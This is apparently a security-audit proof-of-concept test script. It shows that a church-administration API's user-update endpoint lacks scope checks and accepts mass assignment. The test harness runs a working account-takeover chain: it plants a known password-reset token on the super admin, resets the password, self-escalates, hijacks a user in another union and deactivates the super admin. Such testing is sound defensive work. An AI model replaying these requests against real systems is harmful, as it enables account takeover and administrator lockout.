// PUT /api/users/:userId has no "may I touch this user" check and writes the
// raw body with $set. A church admin takes over the real super admin's account,
// edits a user in another union, and locks the super admin out.
const crypto = require('crypto');
const { run } = require('./_harness');
run('02 PUT /api/users/:userId - no scope check + mass assignment', async (ctx, r) => {
  const t = await ctx.login(ctx.users.churchAdminA1x.email);
  const api = ctx.as(t);
  const superId = ctx.users.superAdmin._id;

  // (a) plant a password-reset token on the super admin, then reset their password
  const known = 'attacker-chosen-reset-token';
  const plant = await api.put(`/api/users/${superId}`).send({
    resetPasswordToken: crypto.createHash('sha256').update(known).digest('hex'),
    resetPasswordExpires: new Date(Date.now() + 3600e3).toISOString(),
  });
  r.step('church admin PUTs resetPasswordToken/resetPasswordExpires onto the SUPER ADMIN',
    `HTTP ${plant.status} "${plant.body.message}"`, 'HTTP 403', plant.status === 200);

  const newPw = 'Attacker!Owns#This2026';
  const reset = await ctx.agent.post('/api/auth/reset-password').send({ token: known, password: newPw });
  r.step('unauthenticated POST /api/auth/reset-password with the planted token',
    `HTTP ${reset.status} "${reset.body.message}"`, 'HTTP 400 invalid token', reset.status === 200);

  const signin = await ctx.agent.post('/api/auth/signin').send({ email: ctx.users.superAdmin.email, password: newPw });
  r.step('sign in as the super admin with the attacker password',
    `HTTP ${signin.status} role=${signin.body?.data?.role?.name} permissions=${JSON.stringify(signin.body?.data?.permissions)}`,
    'HTTP 401', signin.status === 200);

  // (b) self-escalate by writing own assignment arrays
  const selfEsc = await api.put(`/api/users/${ctx.users.churchAdminA1x._id}`).send({
    unionAssignments: [{ union: ctx.orgs.unionB._id, role: ctx.roles.union_admin._id }],
  });
  const me = await ctx.models.User.findById(ctx.users.churchAdminA1x._id);
  r.step('church admin PUTs unionAssignments (union B, union_admin) onto themselves',
    `HTTP ${selfEsc.status}; stored unionAssignments=${me.unionAssignments.length}`,
    'HTTP 403 / assignment arrays not writable here', me.unionAssignments.length > 0);

  // (c) cross-organisation edit: a user in another union
  const victim = ctx.users.churchAdminB1x;
  const cross = await api.put(`/api/users/${victim._id}`).send({ email: 'hijacked@test.invalid', name: 'Hijacked' });
  const v = await ctx.models.User.findById(victim._id);
  r.step('church admin (union A) changes name+email of a church admin in union B',
    `HTTP ${cross.status}; stored email=${v.email}`, 'HTTP 403; email unchanged', v.email === 'hijacked@test.invalid');

  // (d) deactivate a super admin
  const off = await api.put(`/api/users/${superId}`).send({ isActive: false });
  const s = await ctx.models.User.findById(superId);
  r.step('church admin sets isActive=false on the super admin',
    `HTTP ${off.status}; stored isActive=${s.isActive}`, 'HTTP 403; isActive stays true', s.isActive === false);
});
